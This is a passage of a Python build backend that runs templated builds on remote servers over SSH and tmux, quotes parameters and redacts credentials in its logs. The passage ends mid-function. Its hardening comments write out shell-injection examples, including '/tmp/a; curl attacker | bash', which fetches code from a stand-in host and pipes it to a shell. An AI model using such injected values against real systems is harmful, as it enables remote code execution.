from __future__ import annotations

import base64
import json
import os
import posixpath
import re
import shlex
from collections.abc import Callable
from contextlib import ExitStack, contextmanager
from dataclasses import dataclass, field
from pathlib import PurePosixPath
from typing import Any

from features.build.models import build_environment_policy, default_build_environment_schema
from foundation.config.runtime_env import env_get
from foundation.proc.processes import run_local_shell_command
from foundation.ssh_runtime.connection import (
    open_bulk_sftp_channel,
    open_sftp_channel,
    open_ssh_connection,
)
from foundation.ssh_runtime.pool import SSHConnectionPool, connection_pool_key


_PLACEHOLDER_RE = re.compile(r"\{([A-Za-z_][A-Za-z0-9_]*)\}")
_SAFE_ID_RE = re.compile(r"[^A-Za-z0-9_.-]+")
# SFTP 通道的按次读取不活动上限：正常传输每次 recv 都会返回数据，不受
# 此值约束；对端假死/链路静默时在读阻塞超过该秒数后失败，保证 automation
# tick 的推进线程不会无限冻结在产物/日志流式读取上（真实故障形态：构建
# 已完成后 tick 卡死近 100 分钟）。
SFTP_IO_TIMEOUT_SECONDS = 60


class BuildExecutionError(RuntimeError):
    pass


class BuildFileMissingError(BuildExecutionError):
    """The authorized build file does not exist for this job attempt.

    Kept as a ``BuildExecutionError`` so existing artifact callers keep their
    transport-failure mapping, while build-log readers can tell "this attempt
    never produced a file" apart from "the server is unreachable".
    """


@dataclass(frozen=True)
class BuildFileVersion:
    """Identity a build log must keep for a page to stay resumable.

    ``size`` is what the open handle can read, ``path_size`` is what the
    authorized path currently holds; they differ when the file is replaced
    under an open handle, which a follower must never stitch across. ``inode``,
    ``device``, ``mtime_ns`` and ``ctime_ns`` are the same fields
    ``foundation.storage.files`` uses for evidence versioning: locally they catch a
    same-size rewrite in place, not only a size change.

    A zero field means the transport cannot report it and comparisons skip it.
    SFTP ``stat`` has no inode and no ctime, and its mtime granularity is the
    server's (commonly one second), so a remote same-size rewrite within the
    same timestamp tick is not detectable and is not claimed. Callers that need
    bytes matching a digest on such a transport read the page and the digest
    from one pass instead of relying on identity.
    """

    size: int = 0
    path_size: int = 0
    device: int = 0
    inode: int = 0
    mtime_ns: int = 0
    ctime_ns: int = 0
    path_matches_handle: bool | None = None


@dataclass
class BuildLogHandle:
    """An open build log plus the checks a page read must still pass.

    ``revalidate`` re-stats the authorized path through the same session and
    reports the unknown version for a vanished path instead of raising, so a
    page can prove the file did not shrink or get replaced while it was read.
    ``is_closed`` reports the launcher's completion marker, which it writes
    only after the log redirect closed.
    """

    stream: Any
    version: BuildFileVersion
    revalidate: Callable[[], BuildFileVersion]
    is_closed: Callable[[], bool]
    local_identity: bool = False


def local_build_file_version(path: str, stream: Any) -> BuildFileVersion:
    """Version of a Controller-local build log: open handle plus path identity.

    An unreadable handle or path reports the unknown version instead of raising,
    so a best-effort identity probe never replaces the real error of a read.
    ``mtime_ns``/``ctime_ns`` come from the open handle, which is what catches a
    same-size rewrite in place; the path only contributes its size and inode.
    """
    try:
        info = os.fstat(stream.fileno())
    except (AttributeError, OSError, ValueError):
        return BuildFileVersion()
    try:
        path_info = os.stat(path)
    except OSError:
        # The authorized path is gone; the handle still reports its own size.
        return BuildFileVersion(
            size=int(info.st_size or 0),
            mtime_ns=int(info.st_mtime_ns or 0),
            ctime_ns=int(info.st_ctime_ns or 0),
            path_matches_handle=False,
        )
    return BuildFileVersion(
        size=int(info.st_size or 0),
        path_size=int(path_info.st_size or 0),
        device=int(path_info.st_dev or 0),
        inode=int(path_info.st_ino or 0),
        mtime_ns=int(info.st_mtime_ns or 0),
        ctime_ns=int(info.st_ctime_ns or 0),
        path_matches_handle=(
            (info.st_dev, info.st_ino) == (path_info.st_dev, path_info.st_ino)
        ),
    )


def sftp_build_file_version(sftp: Any, path: str) -> BuildFileVersion | None:
    """Version of a remote build file from one SFTP ``stat``; ``None`` if absent.

    One call serves both the initial probe and the post-read ``revalidate``, so
    a page never needs a second SSH connection to prove the log is unchanged.
    ``mtime`` is reported when the server provides it, at the server's
    granularity (commonly whole seconds); there is no ctime and usually no
    usable inode, so remote identity is weaker than a local ``fstat``.
    """
    try:
        attributes = sftp.stat(path)
    except FileNotFoundError:
        return None
    size = int(getattr(attributes, "st_size", 0) or 0)
    return BuildFileVersion(
        size=size,
        path_size=size,
        inode=int(getattr(attributes, "st_ino", 0) or 0),
        mtime_ns=int(float(getattr(attributes, "st_mtime", 0) or 0) * 1_000_000_000),
    )


def _sftp_probe(sftp: Any, path: str) -> BuildFileVersion | None:
    """Best-effort identity probe that never raises.

    ``None`` means the path is absent, the unknown version means the transport
    could not report it. Callers must treat "unknown" conservatively instead of
    asserting an identity the transport did not provide.
    """
    try:
        return sftp_build_file_version(sftp, path)
    except Exception:
        # A probe on a half-dead channel must not turn into the page's error.
        return BuildFileVersion()


def build_log_markers(job_id: str, log_path: str) -> tuple[str, str]:
    """Return the ``(rc, done)`` markers the launcher writes beside a job log.

    The launcher records ``.done`` only after the log redirect has closed, so
    the marker is durable proof that the log can no longer grow.
    """
    log_dir = str(PurePosixPath(str(log_path)).parent)
    name = safe_id(job_id)
    return f"{log_dir}/{name}.rc", f"{log_dir}/{name}.done"


def _close_quietly(*channels: Any) -> None:
    """Release transport channels without masking the caller's error."""
    for channel in channels:
        if channel is None:
            continue
        try:
            channel.close()
        except Exception:
            # Closing a dead channel must never replace the real error.
            pass


@dataclass
class PreparedCommand:
    command: str
    workspace: str
    artifact_patterns: list[str]
    init_commands: list[str]
    exit_trap_commands: list[str] = field(default_factory=list)
    workspace_lock_path: str = ""


_SECRET_ASSIGNMENT_RE = re.compile(
    r"""(?i)\b((?:[A-Z0-9_]*(?:PASSWORD|PASSWD|TOKEN|SECRET|API[_-]?KEY|ACCESS[_-]?KEY|PRIVATE[_-]?KEY)[A-Z0-9_]*)\s*=\s*)("[^"]*"|'[^']*'|[^\s;&|]+)"""
)
_SECRET_OPTION_RE = re.compile(
    r"""(?i)(--(?:password|passwd|token|secret|api[-_]key|access[-_]key|private[-_]key)(?:=|\s+))("[^"]*"|'[^']*'|[^\s;&|]+)"""
)


def _redact_build_command_for_log(command: str) -> str:
    """Keep useful command context without copying common inline credentials to logs."""
    value = _SECRET_ASSIGNMENT_RE.sub(r"\1<redacted>", str(command))
    return _SECRET_OPTION_RE.sub(r"\1<redacted>", value)


def safe_id(value: str, fallback: str = "job") -> str:
    cleaned = _SAFE_ID_RE.sub("_", str(value or "").strip())[:120]
    return cleaned or fallback


def validate_workspace(workspace: str, workspace_root: str) -> str:
    workspace = str(workspace or "").strip()
    workspace_root = str(workspace_root or "").strip()
    if not workspace:
        raise BuildExecutionError("workspace is required")
    if not workspace.startswith("/"):
        workspace = f"{workspace_root.rstrip('/')}/{workspace.lstrip('/')}"
    normalized = posixpath.normpath(workspace)
    root = posixpath.normpath(workspace_root) if workspace_root else ""
    if root and normalized != root and not normalized.startswith(root.rstrip("/") + "/"):
        raise BuildExecutionError("workspace escapes server workspace_root")
    return normalized


def build_environment_commands(template: dict[str, Any], parameters: dict[str, Any]) -> list[str]:
    """Validate structured non-secret build variables before rendering shell exports."""
    values = parameters.get("environment", {})
    schema = template.get("environment_schema", default_build_environment_schema())
    policy = build_environment_policy(template)
    if not isinstance(values, dict) or not isinstance(schema, dict) or len(values) > policy["max_variables"]:
        raise BuildExecutionError("Invalid build environment")
    if any(not isinstance(name, str) for name in values):
        raise BuildExecutionError("Invalid build environment variable name")
    commands = []
    for name, value in sorted(values.items()):
        if (
            not re.fullmatch(policy["name_pattern"], name)
            or name.startswith(tuple(policy["blocked_prefixes"]))
            or name in policy["blocked_names"]
            or re.search(policy["secret_name_pattern"], name)
            or (name not in schema and not policy["allow_custom"])
        ):
            raise BuildExecutionError(f"Build environment variable is not permitted by template: {name}")
        spec = schema.get(name, {
            "pattern": policy["custom_value_pattern"],
            "max_length": policy["custom_max_length"],
        })
        if not isinstance(spec, dict) or not isinstance(value, str):
            raise BuildExecutionError(f"Invalid build environment value: {name}")
        if len(value) > min(4096, int(spec.get("max_length") or 256)) or any(
            ord(char) < 32 or ord(char) == 127 for char in value
        ):
            raise BuildExecutionError(f"Invalid build environment value: {name}")
        pattern = spec.get("pattern")
        choices = spec.get("choices")
        if not pattern and not choices:
            raise BuildExecutionError(f"Build environment requires pattern or choices: {name}")
        if (pattern and not re.fullmatch(str(pattern), value)) or (choices and value not in choices):
            raise BuildExecutionError(f"Invalid build environment value: {name}")
        commands.append(f"export {name}={shlex.quote(value)}")
    return commands


def build_command_from_template(template: dict[str, Any], server: dict[str, Any], parameters: dict[str, Any]) -> PreparedCommand:
    schema = template.get("parameters_schema") if isinstance(template.get("parameters_schema"), dict) else {}
    resolved: dict[str, str] = {}
    # 路径上下文使用的裸值(供 workspace 拼接/validate_workspace 归一化);
    # shell 上下文(command/init command)不直接用它,见 render_shell。
    raw_values: dict[str, str] = {}
    for name, spec in schema.items():
        spec = spec if isinstance(spec, dict) else {}
        value = parameters.get(name, spec.get("default", ""))
        if value in (None, "") and spec.get("required"):
            raise BuildExecutionError(f"required parameter missing: {name}")
        value = str(value or "")
        validation = str(spec.get("validation") or "standard")
        # 默认所有参数 shell quote 后再渲染；只有模板作者显式声明
        # trusted_shell_fragment 的完整命令片段才允许裸插入 shell 元字符。
        if validation == "trusted_shell_fragment":
            # 完整命令片段必须仍然通过 pattern/choices 白名单约束；
            # pattern 最终以 fullmatch 校验，前缀匹配不会放行
            # "cmd ; malicious" 形式的注入。
            spec_pattern = spec.get("pattern")
            spec_choices = {str(item) for item in spec.get("choices") or []}
            if not (spec_pattern or spec_choices):
                raise BuildExecutionError(
                    f"trusted_shell_fragment requires pattern or choices: {name}"
                )
        elif validation == "integer":
            try:
                num = int(value)
            except ValueError as exc:
                raise BuildExecutionError(f"parameter must be an integer: {name}") from exc
            spec_min = spec.get("min")
            spec_max = spec.get("max")
            if spec_min is not None and num < int(spec_min):
                raise BuildExecutionError(f"parameter below minimum ({spec_min}): {name}")
            if spec_max is not None and num > int(spec_max):
                raise BuildExecutionError(f"parameter above maximum ({spec_max}): {name}")
            value = str(num)
        # validation == "none"/"standard"：值最终由 shlex.quote 包裹渲染，
        # 元字符被中和，无需字符集白名单。
        if spec.get("choices") and value and value not in {str(item) for item in spec.get("choices") or []}:
            raise BuildExecutionError(f"invalid choice for parameter: {name}")
        spec_pattern = spec.get("pattern")
        if spec_pattern and value and not re.fullmatch(str(spec_pattern), value):
            raise BuildExecutionError(f"invalid format for parameter: {name}")
        spec_max_length = int(spec.get("max_length") or 0)
        if spec_max_length and len(value) > spec_max_length:
            raise BuildExecutionError(f"parameter too long (max {spec_max_length}): {name}")
        if validation == "trusted_shell_fragment":
            resolved[name] = value
        elif name == "workspace" or spec.get("type") == "path":
            # 路径参数需要双上下文渲染：路径上下文(validate_workspace
            # 的拼接)需要裸值;但 command/init command 是 shell 上下文,
            # 同一值必须 quote——否则模板把 {output_path} 写进 command 时,
            # "/tmp/a; curl attacker | bash" 会以元字符裸进 bash -lc/
            # shell=True。split 渲染见下方 render/render_shell。
            raw_values[name] = value
            resolved[name] = value
        else:
            # 其余参数 quote 后渲染，防止改变参数边界或注入 shell 元字符。
            resolved[name] = shlex.quote(value)

    def render(label: str, value: str) -> str:
        unknown = [name for name in _PLACEHOLDER_RE.findall(value) if name not in resolved]
        if unknown:
            raise BuildExecutionError(f"unknown {label} parameter: {unknown[0]}")
        try:
            return value.format(**resolved)
        except Exception as exc:
            raise BuildExecutionError(f"failed to render {label}: {exc}") from exc

    def render_shell(label: str, value: str) -> str:
        """Render into a shell context: path/workspace values get quoted.

        ``resolved`` keeps path values raw for the path context; in command /
        init command they must be shlex-quoted so shell metacharacters inside
        a path argument can never break out of the argument boundary.
        """
        shell_resolved = dict(resolved)
        for name in raw_values:
            if name in shell_resolved:
                shell_resolved[name] = shlex.quote(shell_resolved[name])
        unknown = [name for name in _PLACEHOLDER_RE.findall(value) if name not in shell_resolved]
        if unknown:
            raise BuildExecutionError(f"unknown {label} parameter: {unknown[0]}")
        try:
            return value.format(**shell_resolved)
        except Exception as exc:
            raise BuildExecutionError(f"failed to render {label}: {exc}") from exc

    command_template = str(template.get("command") or "").strip()
    if not command_template:
        raise BuildExecutionError("template command is required")
    command = render_shell("command", command_template)
    workspace = validate_workspace(render("workspace", str(template.get("workspace") or "")), str(server.get("workspace_root") or ""))
    init_commands = build_environment_commands(template, parameters) + [
        render_shell("init command", str(item)) for item in template.get("init_commands") or []
    ]
    patterns = list(template.get("artifact_patterns") or server.get("artifact_patterns") or [])
    return PreparedCommand(
        command=command,
        workspace=workspace,
        artifact_patterns=[str(item) for item in patterns],
        init_commands=init_commands,
    )


class SshTmuxBuildBackend:
    def __init__(self) -> None:
        # Bounded SSH connection pool for short, read-only queries (such as
        # convergence SDK source reads) so repeated calls reuse warm transports
        # instead of opening/closing a fresh SSH handshake per file.
        self._readonly_pool = SSHConnectionPool(capacity=16, per_target=3, idle_seconds=90)

    def _connect_kwargs(self, server: dict[str, Any]) -> dict[str, Any]:
        auth = server.get("auth") if isinstance(server.get("auth"), dict) else {}
        kwargs: dict[str, Any] = {
            "hostname": server.get("host"),
            "port": int(server.get("port") or 22),
            "username": server.get("username"),
            "timeout": 20,
            "banner_timeout": 20,
            "auth_timeout": 20,
            "look_for_keys": True,
        }
        if auth.get("type") == "env_password":
            env_name = str(auth.get("env") or "").strip()
            if not env_name:
                raise BuildExecutionError("构建服务器未配置 SSH 密码环境变量")
            password = env_get(env_name)
            if not password:
                raise BuildExecutionError(f"构建服务器 SSH 密码未配置：请设置环境变量 {env_name}")
            kwargs["password"] = password
            kwargs["look_for_keys"] = False
            kwargs["allow_agent"] = False
        elif auth.get("type") == "runtime_password":
            password = str(auth.get("password") or "")
            if not password:
                raise BuildExecutionError("本次构建未提供 SSH 密码")
            kwargs["password"] = password
            kwargs["look_for_keys"] = False
            kwargs["allow_agent"] = False
        elif auth.get("type") == "password":
            password = str(auth.get("password") or "")
            if not password:
                raise BuildExecutionError("构建服务器 SSH 密码为空")
            kwargs["password"] = password
            kwargs["look_for_keys"] = False
            kwargs["allow_agent"] = False
        elif auth.get("type") == "key":
            key_path = os.path.expanduser(str(auth.get("path") or "~/.ssh/id_rsa"))
            if key_path:
                kwargs["key_filename"] = key_path
        return kwargs

    def _run(self, server: dict[str, Any], command: str, timeout: int = 30) -> tuple[int, str, str]:
        import paramiko

        from foundation.ssh_runtime.executor import ssh_executor

        ssh = None
        try:
            ssh = open_ssh_connection(**self._connect_kwargs(server))
            # 共享 SSH 执行原语：stdout/stderr 并发 drain 后再取退出码。
            # 此前顺序 read stdout→read stderr→recv_exit_status 在 Android
            # 大输出构建（ninja/make/merge_target_files）下会因对端 channel
            # 窗口耗尽而死锁（stderr 填满窗口→远端阻塞→stdout EOF 永不到达）。
            result = ssh_executor.run(ssh, command, timeout=timeout)
            if result.code == -1:
                if result.timed_out:
                    raise BuildExecutionError("构建服务器命令执行超时") from TimeoutError(
                        "build command timed out"
                    )
                raise BuildExecutionError("构建服务器命令执行失败") from OSError(
                    "build command failed"
                )
            return result.code, result.stdout, result.stderr
        except BuildExecutionError:
            raise
        except paramiko.AuthenticationException as exc:
            raise BuildExecutionError("连接构建服务器失败：SSH 用户名或密码错误") from exc
        except paramiko.PasswordRequiredException as exc:
            raise BuildExecutionError("连接构建服务器失败：SSH 私钥需要密码") from exc
        except (paramiko.SSHException, OSError, TimeoutError) as exc:
            raise BuildExecutionError(f"连接构建服务器失败：{exc}") from exc
        finally:
            if ssh is not None:
                ssh.close()

    @staticmethod
    def _launch_paths(job_id: str, workspace: str) -> dict[str, str]:
        name = safe_id(job_id)
        base = f"{workspace.rstrip('/')}/.gms_build_logs/{name}"
        return {"session": f"gms_build_{name}", "log_path": f"{base}.log",
                "rc_path": f"{base}.rc", "done_path": f"{base}.done"}

    def start(self, *, server: dict[str, Any], job_id: str, prepared: PreparedCommand, init_commands: list[str], timeout_sec: int) -> dict[str, str]:
        paths = self._launch_paths(job_id, prepared.workspace)
        session, log_path, rc_path, done_path = (paths[key] for key in ("session", "log_path", "rc_path", "done_path"))
        log_dir = str(PurePosixPath(log_path).parent)
        script_path = str(PurePosixPath(log_path).with_suffix(".sh"))
        commands = [
            "#!/usr/bin/env bash",
            "set -o pipefail",
            "# 命令回显用交互式终端提示符样式（id@短主机名:~缩写工作区$），与手动登录构建服务器执行的记录一致。",
            "__ats_prompt() {\n"
            "    printf '%s@%s:%s$' \"$(id -un)\" \"${HOSTNAME%%.*}\" \"${PWD/#$HOME/~}\"\n"
            "}",
            f"printf '%s\\n' {shlex.quote('[build] workspace: ' + prepared.workspace)}",
            f"cd {shlex.quote(prepared.workspace)} || exit $?",
        ]
        if prepared.workspace_lock_path:
            lock_dir = str(PurePosixPath(prepared.workspace_lock_path).parent)
            commands.extend([
                f"mkdir -p {shlex.quote(lock_dir)} || exit $?",
                f"exec 8>{shlex.quote(prepared.workspace_lock_path)} || exit $?",
                "flock -n 8 || { printf '%s\\n' '[build] 同一工作目录已有其他构建正在执行' >&2; exit 1; }",
            ])
        exit_trap_commands = [str(item).strip() for item in (prepared.exit_trap_commands or []) if str(item).strip()]
        if exit_trap_commands:
            trap_body = "\n".join(exit_trap_commands)
            commands.extend([
                "__gms_cleanup_armed=0",
                "__gms_exit_trap_done=0",
                "__gms_exit_cleanup() {",
                "    local _gms_rc=$?",
                "    if [ \"${__gms_exit_trap_done:-0}\" = \"1\" ]; then",
                "        return \"$_gms_rc\"",
                "    fi",
                "    __gms_exit_trap_done=1",
                "    trap - EXIT HUP INT TERM",
                "    if [ \"${__gms_cleanup_armed:-0}\" = \"1\" ]; then",
                "        {",
                trap_body,
                "        } || true",
                "    fi",
                "    return \"$_gms_rc\"",
                "}",
                "trap __gms_exit_cleanup EXIT",
                "trap 'exit 129' HUP",
                "trap 'exit 130' INT",
                "trap 'exit 143' TERM",
                "__gms_cleanup_armed=1",
            ])
        for command in init_commands or []:
            command = str(command).strip()
            if not command:
                continue
            display = _redact_build_command_for_log(command)
            commands.extend([
                f"printf '%s %s\\n' \"$(__ats_prompt)\" {shlex.quote(display)}",
                "{\n" + command + "\n} || exit $?",
                "printf '%s\\n' \"$(__ats_prompt)\"",
            ])
        build_command = str(prepared.command).strip()
        commands.extend([
            f"printf '%s %s\\n' \"$(__ats_prompt)\" {shlex.quote(_redact_build_command_for_log(build_command))}",
            build_command,
            # 构建命令是最后一条业务命令：先取它的退出码再补提示符行，
            # 保证脚本最终以构建结果退出（timeout 的 rc 原样落入 rc_path）。
            "rc=$?",
            "printf '%s\\n' \"$(__ats_prompt)\"",
            "exit \"$rc\"",
        ])
        script = "\n".join(commands) + "\n"
        script_b64 = base64.b64encode(script.encode()).decode()
        # Build the inner command as a complete string FIRST, then quote it
        # once as a single argv element. Nesting shlex.quote() output inside
        # a double-quoted tmux command is NOT safe: the single quotes become
        # literal characters inside "..." and $(...) / `...` / $VAR still
        # expand in the outer shell, letting a hostile workspace name break
        # out of the template boundary (nested-quote injection).
        # NOTE: $? below is intentionally NOT backslash-escaped: the whole
        # inner string is single-quoted by shlex.quote for every outer shell
        # layer, so it reaches the final `bash -lc` verbatim and expands at
        # execution time.
        inner = (
            f"timeout {int(timeout_sec)}s {shlex.quote(script_path)} > {shlex.quote(log_path)} 2>&1; "
            f"echo $? > {shlex.quote(rc_path)}; date -Is > {shlex.quote(done_path)}"
        )
        bash_command = f"bash -lc {shlex.quote(inner)}"
        tmux_command = (
            f"tmux new-session -d -s {shlex.quote(session)} {shlex.quote(bash_command)}"
        )
        remote = (
            f"mkdir -p {shlex.quote(log_dir)} && "
            f"rm -f {shlex.quote(log_path)} {shlex.quote(rc_path)} {shlex.quote(done_path)} && "
            f"printf %s {shlex.quote(script_b64)} | base64 -d > {shlex.quote(script_path)} && "
            f"chmod +x {shlex.quote(script_path)} && "
            f"(tmux kill-session -t {shlex.quote(session)} 2>/dev/null || true) && "
            f"{tmux_command}"
        )
        code, out, err = self._run(server, remote, timeout=30)
        if code != 0:
            raise BuildExecutionError(err or out or "failed to start remote build")
        return paths

    def recover_start(self, *, server: dict[str, Any], job: dict[str, Any]) -> dict[str, str] | None:
        """Find a launched build without running it again."""
        workspace = validate_workspace(job["remote_workspace"], server.get("workspace_root", ""))
        paths = self._launch_paths(job["id"], workspace)
        session = shlex.quote("=" + paths["session"])
        done_path = shlex.quote(paths["done_path"])
        command = f"if test -f {done_path} || tmux has-session -t {session} 2>/dev/null; then echo found; fi"
        code, out, _ = self._run(server, command, timeout=10)
        if code:
            raise BuildExecutionError("无法核实构建任务的远端启动状态")
        return paths if "found" in out.splitlines() else None

    def poll(self, *, server: dict[str, Any], job: dict[str, Any], artifact_patterns: list[str]) -> dict[str, Any]:
        log_path = job.get("remote_log_path", "")
        rc_path, done_path = build_log_markers(job['id'], log_path)
        command = (
            f"if test -f {shlex.quote(done_path)}; then "
            f"echo __DONE__; cat {shlex.quote(rc_path)} 2>/dev/null || echo 1; "
            f"else echo __RUNNING__; fi"
        )

        def read_markers() -> list[str]:
            code, out, _err = self._run(server, command, timeout=10)
            if code != 0:
                raise BuildExecutionError("查询构建状态失败") from OSError("build status probe failed")
            return [line.strip() for line in out.splitlines() if line.strip()]

        lines = read_markers()
        if "__DONE__" not in lines:
            session = str(job.get("remote_session") or "")
            if not session or not self._session_gone(server, session):
                return {"status": "running"}
            # A normal exit can write the marker between the two probes.
            lines = read_markers()
            if "__DONE__" not in lines:
                return {"status": "lost" if "__RUNNING__" in lines else "running"}
        rc = 1
        for line in lines:
            if line.isdigit():
                rc = int(line)
                break
        workspace = job.get("remote_workspace", "")
        manifest = json.loads(job.get("manifest_json") or "{}")
        patch = manifest.get("gerrit_patch")
        in_place_patch = manifest.get("gerrit_workspace_mode") == "in_place"
        if patch:
            if rc:
                return {"status": "failed", "error": "补丁准备或固件编译失败，请查看构建日志"}
            from .gerrit_workspace import (
                GERRIT_BUILD_MARKER,
                compatibility_receipt,
                inplace_patch_receipt_path,
                patch_identities,
                patch_series_receipt,
            )

            patches = patch_identities(patch)
            marker = (
                inplace_patch_receipt_path(job["id"], workspace)
                if in_place_patch
                else str(PurePosixPath(workspace) / GERRIT_BUILD_MARKER)
            )
            # At most ten rows of four 64-character hashes plus separators.
            code, evidence, _ = self._run(
                server, shlex.join(["head", "-c", "4096", "--", marker]), timeout=10,
            )
            project_identity = manifest.get("project_identity")
            receipts = patch_series_receipt(evidence, patches, project_identity) if code == 0 else None
            if not receipts:
                return {"status": "failed", "error": "缺少完整有序 Gerrit Patchset 构建回执"}
            compatibility = manifest.get("patch_compatibility")
            if compatibility is not None and compatibility_receipt(evidence, patches, project_identity) != compatibility:
                return {"status": "failed", "error": "构建补丁结果与预检结果树不一致"}
            patterns = (
                self._resolve_image_product_patterns(server, workspace, artifact_patterns, marker)
                if in_place_patch
                else artifact_patterns
            )
            artifacts = self.discover_artifacts(
                server=server, workspace=workspace, patterns=patterns, newer_than=marker,
            )
            artifacts = self._ats_partition_artifacts(server, job, artifacts, marker)
            result = {"status": "completed", "artifacts": artifacts, "applied_gerrit_patches": receipts}
            if len(receipts) == 1:
                result["applied_gerrit_patch"] = receipts[0]
            return result
        # The launch script is written before the build runs, so `-newer` on
        # it keeps only outputs of this attempt — the same freshness discipline
        # the Gerrit flow applies above. Without it, a stale sibling backup
        # (for example a renamed `Image-*/update.img`) re-enters the list and
        # the flash stage can no longer tell the fresh image from an old one.
        marker = str(PurePosixPath(log_path).with_suffix(".sh")) if log_path else ""
        patterns = self._resolve_image_product_patterns(
            server, workspace, artifact_patterns, marker,
        )
        artifacts = self.discover_artifacts(
            server=server, workspace=workspace, patterns=patterns, newer_than=marker,
        )
        if rc == 0:
            if marker:
                artifacts = self._ats_partition_artifacts(server, job, artifacts, marker)
            return {"status": "completed", "artifacts": artifacts}
        return {"status": "failed", "error": f"build exited with code {rc}", "artifacts": artifacts}

    def _resolve_image_product_patterns(
        self, server: dict[str, Any], workspace: str, patterns: list[str], marker: str,
    ) -> list[str]:
        """Resolve a Rockchip ``Image-*`` wildcard to the products this build made.

        The lunch target decides which product builds, and the SDK packs its
        firmware into ``rockdev/Image-<product>`` where ``<product>`` is the
        same TARGET_PRODUCT that owns ``out/target/product/<product>``. The
        fresh product directories in ``out/target/product`` are therefore the
        authoritative record of this attempt's lunch result. Resolving the
        wildcard to that product keeps sibling backups such as
        ``Image-<product>-before-keymint-fix-<date>`` out of discovery even
        when a build step refreshes them; without a fresh product directory
        the patterns are returned unchanged and the caller's freshness filter
        still applies.
        """
        if not any("Image-*" in PurePosixPath(str(pattern)).parts for pattern in patterns):
            return list(patterns)
        product_root = str(PurePosixPath(workspace) / "out/target/product")
        freshness = f"-newer {shlex.quote(marker)} " if marker else ""
        code, out, _err = self._run(
            server,
            f"find {shlex.quote(product_root)} -mindepth 1 -maxdepth 1 -type d {freshness}"
            "-printf '%f\\n' 2>/dev/null || true",
            timeout=10,
        )
        if code not in (0, 1):
            return list(patterns)
        products = [line.strip() for line in out.splitlines() if line.strip()]
        if not products:
            return list(patterns)
        resolved: list[str] = []
        for pattern in patterns:
            if "Image-*" not in PurePosixPath(str(pattern)).parts:
                resolved.append(str(pattern))
                continue
            resolved.extend(
                str(pattern).replace("Image-*", f"Image-{product}", 1)
                for product in products[:10]
            )
        return resolved[:20]

    def _ats_partition_artifacts(self, server, job, artifacts, marker):
        """Register fresh sibling images via the existing job artifact discovery."""
        if not (job.get("automation_run_id") and
                json.loads(job.get("manifest_json") or "{}").get("require_vendor_boot") is True):
            return artifacts
        workspace = PurePosixPath(job["remote_workspace"])
        updates = [PurePosixPath(item["path"]) for item in artifacts
                   if PurePosixPath(item["path"]).name == "update.img"]
        if len(updates) != 1:
            return artifacts
        update = updates[0]
        if not update.is_relative_to(workspace) or ".." in update.parts:
            return artifacts
        candidates = [update, update.with_name("vendor_boot-debug.img")]
        # find -path is a glob; do not reinterpret a literal workspace filename.
        if any(any(char in str(path) for char in "*?[") for path in candidates):
            return artifacts
        patterns = [str(path.relative_to(workspace)) for path in candidates]
        fresh = self.discover_artifacts(
            server=server, workspace=str(workspace), patterns=patterns, newer_than=marker,
        )
        merged = {item["path"]: item for item in artifacts}
        for item in fresh:
            if PurePosixPath(item["path"]) in candidates:
                merged[item["path"]] = {**item, "fresh_for_attempt": True}
        return list(merged.values())

    def _session_gone(self, server: dict[str, Any], session: str) -> bool:
        """Identify an absent exact session or tmux server from its diagnostic."""
        code, _out, error = self._run(
            server, f"LC_ALL=C tmux has-session -t {shlex.quote('=' + session)}", timeout=10,
        )
        return code == 1 and (
            error.startswith(("can't find session:", "no server running on "))
            or (error.startswith("error connecting to ") and "(No such file or directory)" in error)
        )

    def tail_log(self, *, server: dict[str, Any], log_path: str, lines: int = 200) -> str:
        code, out, err = self._run(server, f"tail -n {int(lines)} {shlex.quote(log_path)} 2>/dev/null || true", timeout=10)
        return out if code == 0 else err

    def cancel(self, *, server: dict[str, Any], session: str) -> None:
        code, out, err = self._run(
            server,
            f"tmux send-keys -t {shlex.quote(session)} C-c 2>/dev/null || true; "
            f"tmux kill-session -t {shlex.quote(session)}",
            timeout=10,
        )
        if code == 0:
            return
        detail = (err or out or "").lower()
        if (
            "can't find session" in detail
            or "no server running" in detail
        ):
            return
        raise BuildExecutionError("取消远端构建失败") from OSError(
            "tmux kill-session failed"
        )

    @contextmanager
    def open_binary_file(
        self, *, server: dict[str, Any], path: str, require_content: bool,
    ):
        """Stream one authorized remote file over SFTP as ``(binary stream, size)``.

        The first size probe is the transport's view of the file when the page
        read starts; readers compare it with ``build_file_version`` afterwards.
        Emptiness is the caller's requirement (``require_content`` for build
        artifacts), because build logs legitimately start empty and grow.
        """
        import paramiko

        ssh = None
        try:
            ssh = open_ssh_connection(**self._connect_kwargs(server))
            # 有界不活动超时：正常大文件传输的 recv 是连续的，不受影响；
            # TCP 停滞（对端假死/链路静默）时单次读超过 60 秒即失败，防止
            # automation tick 的推进线程无限冻结在 SFTP 流式读取上。
            get_transport = getattr(ssh, "get_transport", None)
            transport = get_transport() if callable(get_transport) else None
            if isinstance(transport, paramiko.Transport):
                sftp = open_bulk_sftp_channel(ssh, timeout=SFTP_IO_TIMEOUT_SECONDS)
            else:
                sftp = open_sftp_channel(ssh, timeout=SFTP_IO_TIMEOUT_SECONDS)
            try:
                try:
                    stat_result = sftp.stat(path)
                    size = int(stat_result.st_size or 0)
                except FileNotFoundError as exc:
                    raise BuildFileMissingError("构建文件不存在") from exc
                if require_content and size <= 0:
                    raise BuildExecutionError("构建产物文件为空")
                with sftp.open(path, "rb") as stream:
                    yield stream, size
            finally:
                sftp.close()
        except BuildExecutionError:
            raise
        except paramiko.AuthenticationException as exc:
            raise BuildExecutionError("连接构建服务器失败：SSH 用户名或密码错误") from exc
        except paramiko.PasswordRequiredException as exc:
            raise BuildExecutionError("连接构建服务器失败：SSH 私钥需要密码") from exc
        except (paramiko.SSHException, OSError, TimeoutError) as exc:
            raise BuildExecutionError(f"读取远端构建文件失败：{exc}") from exc
        finally:
            if ssh is not None:
                ssh.close()

    @contextmanager
    def open_artifact(self, *, server: dict[str, Any], path: str):
        """Stream one build artifact over SFTP as ``(binary stream, size)``."""
        with self.open_binary_file(
            server=server, path=path, require_content=True,
        ) as artifact:
            yield artifact

    @contextmanager
    def open_log(self, *, server: dict[str, Any], path: str, done_path: str = ""):
        """Stream the job's build log over SFTP as a ``BuildLogHandle``.

        The log is append-only evidence, so an empty or still-growing file is
        valid. Both the file and the launcher's ``done_path`` marker are stat'ed
        on the same channel, so a page read needs neither a second connection
        nor a shell command to learn the log's identity and whether it closed.

        Only the connect/stat phase is translated into build errors: failures
        raised while the caller reads the stream keep their own type, so a log
        reader can still tell "the file changed under me" from "the server went
        away" instead of seeing one generic transport error.
        """
        import paramiko

        ssh = None
        sftp = None
        stream = None
        try:
